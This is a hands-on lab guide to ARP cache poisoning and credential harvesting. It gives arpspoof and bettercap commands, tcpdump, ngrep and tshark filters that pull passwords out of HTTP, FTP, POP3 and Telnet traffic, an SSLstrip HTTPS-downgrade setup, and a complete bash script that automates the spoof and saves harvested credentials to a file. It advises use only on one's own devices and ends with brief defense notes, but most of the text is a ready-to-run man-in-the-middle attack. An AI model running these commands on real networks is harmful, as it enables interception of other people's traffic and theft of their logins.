# ARP Poisoning + Credential Harvesting — Full Lab

## Overview

A complete pipeline: ARP spoof a target on your network → intercept all traffic → extract credentials from unencrypted protocols. Run this against your **own devices only**.

---

## 1. The Pipeline

```
Target → Your Laptop (MITM) → Router → Internet
                  ↓
           Capture & Extract
         (HTTP, FTP, Telnet, POP3, SMTP)
```

---

## 2. Set Up the Attack

### Enable IP forwarding

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```

### Install tools

```bash
sudo apt install -y dsniff arpspoof tcpdump bettercap
```

### Find your targets

```bash
# Scan your network
nmap -sn 192.168.1.0/24

# Note:
# - ROUTER_IP = your gateway (usually 192.168.1.1)
# - TARGET_IP = your phone/second machine (e.g., 192.168.1.10)
```

---

## 3. ARP Spoof

### Basic ARP spoof with arpspoof

```bash
# Tell target we are the router
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1 &

# Tell router we are the target
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.10 &
```

### Or use bettercap (all-in-one)

```bash
sudo bettercap -eval "set arp.spoof.targets 192.168.1.10; arp.spoof on; net.sniff on"
```

### Verify the spoof is working

```bash
# On the target device, check the ARP table:
arp -a
# The gateway IP should show your laptop's MAC, not the router's
```

---

## 4. Capture Everything

```bash
# Full packet capture
sudo tcpdump -i eth0 host 192.168.1.10 -w full-capture.pcap

# Or use tshark for protocol dissection
sudo tshark -i eth0 host 192.168.1.10
```

---

## 5. Extract Credentials in Real-Time

### Automatic with dsniff

```bash
sudo dsniff -i eth0
```

dsniff automatically extracts and displays:
- HTTP form passwords (POST requests)
- FTP usernames/passwords
- Telnet session credentials
- POP3/IMAP email passwords
- SMTP auth
- IRC nicknames/passwords
- NNTP credentials

### Manual extraction with tcpdump

```bash
# Watch for HTTP POST requests with login data
sudo tcpdump -i eth0 host 192.168.1.10 and port 80 -A | grep -E "(password|passwd|login|user|auth)" --line-buffered

# Extract full HTTP streams
sudo tcpdump -i eth0 host 192.168.1.10 and port 80 -A
```

### Extract with ngrep (grep for network)

```bash
sudo ngrep -i "password|passwd|login|user" port 80 and host 192.168.1.10
```

### Extract emails (POP3)

```bash
sudo tcpdump -i eth0 host 192.168.1.10 and port 110 -X
# Plaintext: USER username, PASS password
```

### Extract FTP credentials

```bash
sudo tcpdump -i eth0 host 192.168.1.10 and port 21 -X
# Plaintext: USER username, PASS password
```

### Extract Telnet sessions (everything is plaintext)

```bash
sudo tcpdump -i eth0 host 192.168.1.10 and port 23 -X
# Every keystroke is visible
```

---

## 6. Bettercap — Full Credential Harvesting Pipeline

```bash
sudo bettercap -eval "
# Set target
set arp.spoof.targets 192.168.1.10

# Enable sniffing with credential extraction
set net.sniff.verbose true
set net.sniff.local true
net.sniff on

# Start ARP spoof
arp.spoof on

# Log everything to a file
set net.sniff.output credentials.pcap

# Start HTTP/HTTPS proxy for deeper inspection
set http.proxy.port 8080
set http.proxy.script /path/to/script.js
http.proxy on
https.proxy on
"
```

---

## 7. SSLstrip — Downgrade HTTPS to HTTP

Modern sites use HTTPS, but some still redirect from HTTP to HTTPS. SSLstrip intercepts this redirect and keeps the connection as HTTP.

```bash
# Install sslstrip
sudo apt install -y sslstrip

# Start MITM + capture
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 10000
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1 &
sudo sslstrip -l 10000 -w sslstrip.log

# Monitor captured credentials
tail -f sslstrip.log
```

**Note:** HSTS-protected sites (banks, Google, etc.) are immune to SSLstrip — the browser refuses HTTP connections.

---

## 8. Full Automation Script

```bash
#!/bin/bash
# ARP Poisoning + Credential Harvesting Lab

INTERFACE="eth0"
TARGET=$1
ROUTER=$(ip route | grep default | awk '{print $3}')

if [ -z "$TARGET" ]; then
    echo "Usage: $0 TARGET_IP"
    echo "Router detected: $ROUTER"
    nmap -sn 192.168.1.0/24
    exit 1
fi

echo "=========================================="
echo "ARP Poisoning + Credential Harvesting Lab"
echo "Target:      $TARGET"
echo "Router:      $ROUTER"
echo "Interface:   $INTERFACE"
echo "=========================================="

# Enable IP forwarding
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Start ARP spoof
echo "[*] Starting ARP spoof..."
sudo arpspoof -i $INTERFACE -t $TARGET $ROUTER > /dev/null 2>&1 &
PID1=$!
sudo arpspoof -i $INTERFACE -t $ROUTER $TARGET > /dev/null 2>&1 &
PID2=$!

# Start credential sniffers
echo "[*] Starting dsniff (credential harvester)..."
sudo dsniff -i $INTERFACE > credentials.txt 2>&1 &
PID3=$!

echo "[*] Starting packet capture..."
sudo tcpdump -i $INTERFACE host $TARGET -w capture.pcap > /dev/null 2>&1 &
PID4=$!

echo ""
echo "Attack running. Press Enter to stop."
echo "Captured credentials will appear in credentials.txt"
read

# Cleanup
echo "[*] Stopping..."
kill $PID1 $PID2 $PID3 $PID4 2>/dev/null
sudo iptables -t nat -F

echo "[*] Done. Check:"
echo "    credentials.txt  - Extracted credentials"
echo "    capture.pcap     - Full packet capture"
```

---

## 9. Post-Capture Analysis

### Analyze the capture file

```bash
# Find all HTTP POST requests (login forms)
tshark -r capture.pcap -Y "http.request.method == POST" -T fields -e http.host -e http.request.uri -e http.file_data

# Extract all usernames from FTP
tshark -r capture.pcap -Y "ftp.request.command == USER" -T fields -e ftp.request.arg

# Extract all passwords from FTP
tshark -r capture.pcap -Y "ftp.request.command == PASS" -T fields -e ftp.request.arg

# Follow TCP streams containing "password"
tshark -r capture.pcap -Y "tcp contains password" -x
```

### Extract files transferred over HTTP

```bash
# Wireshark: File → Export Objects → HTTP
# Or command-line
foremost -t png,jpg,pdf -i capture.pcap
```

---

## 10. Test with a Vulnerable Service

Run this on the **target** machine to confirm the attack works:

```bash
# Target: Start a fake HTTP login page
python3 -m http.server 80

# Or test with FTP
python3 -m pyftpdlib -p 21 -w

# Or test with Telnet
telnetd
```

Then open a browser on target, visit a non-HTTPS site or the local server, enter test credentials, and watch them appear in dsniff.

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `arpspoof` | ARP cache poisoning |
| `dsniff` | Automatic credential extraction |
| `tcpdump` | Raw packet capture |
| `tshark` | Packet analysis and filtering |
| `ngrep` | Network grep for keywords |
| `sslstrip` | HTTPS downgrade attack |
| `bettercap` | All-in-one MITM framework |

---

## Defense Notes

- **HTTPS protects content** — but target must type HTTPS manually (SSLstrip catches auto-redirects)
- **HSTS** prevents SSLstrip — preloaded HSTS sites (banks, Google) are safe
- **VPN / Tor** protects against ARP spoofing entirely (encrypted tunnel)
- **Static ARP entries** prevent spoofing:
  ```bash
  sudo arp -s 192.168.1.1 AA:BB:CC:DD:EE:FF
  ```
- **ARP monitoring tools** (arpwatch, snort) detect anomalies
- **After this lab**: understand why all your traffic should go through a VPN on untrusted networks
